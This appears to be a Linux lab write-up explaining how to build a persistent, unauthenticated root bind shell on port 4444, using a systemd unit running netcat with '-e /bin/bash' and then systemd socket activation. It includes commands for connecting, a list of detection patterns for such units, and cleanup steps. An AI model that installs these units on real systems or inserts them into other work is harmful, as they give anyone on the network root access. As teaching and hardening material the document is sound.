# Network shell with systemd + netcat (bind shell)

Exercise from [`comandi_utili.sh`](./comandi_utili.sh):

> *"Creare uno unit file di systemd per permettere una shell aperta a tutti sulla
> rete (netcat in modalità listen con il processo /bin/bash) e provare a
> connettersi dalla propria macchina usando netcat."*

> ⚠️ **Lab only.** Shell with **no authentication**, running as **root**, in
> **plaintext**, exposed to anyone who can reach the port. It's basically a
> backdoor: fine on an isolated VM / CTF, catastrophic on a real host (see [§6](#6-hardening)).

---

## TL;DR

```bash
# 1. Server: a netcat that supports -e (the Debian/Ubuntu default does NOT)
sudo apt install netcat-traditional      # Fedora/RHEL: sudo dnf install nmap-ncat

# 2. Server: unit file
sudo tee /etc/systemd/system/netcat-shell.service > /dev/null <<'EOF'
[Unit]
Description=Netcat bind shell TCP 4444 (LAB ONLY - no auth)
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/nc -lvnp 4444 -e /bin/bash
Restart=always
RestartSec=2

[Install]
WantedBy=multi-user.target
EOF

# 3. Server: activate
sudo systemctl daemon-reload
sudo systemctl enable --now netcat-shell.service

# 4. Client: connect
nc <SERVER_IP> 4444
```

---

## 1. What a bind shell is

`netcat` in **listen** mode opens a TCP port and waits. With `-e /bin/bash` it
attaches the socket to bash's stdin/stdout: what the client sends becomes a
command, the output comes back → **remote shell**.

- **bind shell** (this exercise): the victim *listens*, the attacker connects in.
- **reverse shell**: the victim connects *out* to the attacker (gets around inbound firewalls/NAT).

Why systemd and not just `nc`? Because `Restart=always` brings the listener back
after every disconnect, `WantedBy=...` restarts it at boot, and the journal logs
the connections (`journalctl -u netcat-shell`).

---

## 2. Which netcat do you have? (the main trap)

"netcat" is a family and **not all of them support `-e`** — the #1 failure of this exercise:

| Variant | Package (Debian/Ubuntu) | `-e`? | Listen syntax |
|---|---|---|---|
| OpenBSD netcat | `netcat-openbsd` (**default!**) | ❌ | `nc -lv 4444` (no `-e`) |
| Traditional netcat | `netcat-traditional` | ✅ | `nc -l -p 4444 -e /bin/bash` |
| Ncat (Nmap) | `ncat` / `nmap-ncat` | ✅ | `ncat -lvnp 4444 -e /bin/bash` |

Check **before** writing the unit: if you see `nc: unrecognized option '-e'` you
have the OpenBSD one → install another. Find the path with `command -v nc` and
adjust binary/flags in `ExecStart` (traditional: `/bin/nc.traditional -l -p 4444 -e /bin/bash`).

---

## 3. The unit file

Create `/etc/systemd/system/netcat-shell.service` (as root):

```ini
[Unit]
Description=Netcat bind shell TCP 4444 (LAB ONLY - no auth)
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/nc -lvnp 4444 -e /bin/bash
Restart=always
RestartSec=2

[Install]
WantedBy=multi-user.target
```

Directives that matter:

- `After=network.target` — **ordering** only (start after the network), not mandatory.
- `Type=simple` — `ExecStart` is the main process and stays in the foreground (correct for netcat).
- `ExecStart=` — **absolute path** (`command -v nc`); it's not run through a shell,
  so no pipes/`&&`/variables, each token is an argv. Flags: `-l` listen, `-v` verbose,
  `-n` no DNS, `-p 4444` port, `-e /bin/bash` exec bash on the connection.
- `Restart=always` — **the key directive**: netcat serves one connection then dies,
  systemd immediately respawns the listener. `RestartSec=2` avoids a too-fast restart loop.
- **No `User=` → runs as root** → whoever connects gets a **root shell**. That's what makes it dangerous.
- `WantedBy=multi-user.target` — what `systemctl enable` links it into so it starts at boot.

---

## 4. Activate and connect

```bash
sudo systemctl daemon-reload                 # after EVERY edit to the unit
sudo systemctl enable --now netcat-shell.service
systemctl status netcat-shell.service        # should be: active (running)
sudo ss -tlnp | grep 4444                     # confirm the port is listening on 0.0.0.0
```

From the client (`ip -4 addr` on the server to find the IP):

```bash
nc 192.168.1.50 4444
# no prompt/banner/password: the blank cursor IS the shell
id      # uid=0(root)  <- confirms: root shell with no authentication
```

`0.0.0.0` = all interfaces (reachable from the LAN). To limit it to local while
testing: add `-s 127.0.0.1` (traditional).

---

## 5. Without netcat (socket activation)

systemd can open the port itself and hand each connection to a fresh process
(`inetd`-style): no netcat, so no `-e` problem. Two files:

```ini
# /etc/systemd/system/shell-socket.socket
[Socket]
ListenStream=4444
Accept=yes

[Install]
WantedBy=sockets.target
```

```ini
# /etc/systemd/system/shell-socket@.service   (@ = one instance per connection)
[Service]
ExecStart=/bin/bash
StandardInput=socket
```

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now shell-socket.socket   # enable the .socket, NOT the @.service
```

- `Accept=yes` → one service instance **per connection** (handles multiple clients in parallel).
- `StandardInput=socket` connects the socket to bash's stdin; stdout follows → bind shell without netcat.
- No `Restart=` needed here: the socket stays open, the service is per-connection.

---

## 6. Hardening

The exam point: this unit file **is a backdoor**. It stacks up: no auth + root +
plaintext + persistent (`enable` + `Restart`) + exposed on `0.0.0.0`.

What a hardening tool scanning `/etc/systemd/system/*.service` should flag:
`ExecStart` with `nc`/`ncat`/`socat` and `-e`/`-c`/`--exec`, or a shell
(`/bin/bash`, `/bin/sh`) as the main process, or `StandardInput=socket` + a shell.

You can reduce the damage (`User=nobody`/`DynamicUser=yes`, `NoNewPrivileges=yes`,
`IPAddressAllow=<ip> / IPAddressDeny=any`), but it's still a shell with no login:
lipstick on a backdoor. **The only correct hardening is not exposing it:** for
remote access use **SSH** (key auth + encryption + auditing).

---

## 7. Cleanup

```bash
sudo systemctl disable --now netcat-shell.service
sudo rm /etc/systemd/system/netcat-shell.service
sudo systemctl daemon-reload
sudo ss -tlnp | grep 4444      # no output = port is free
```
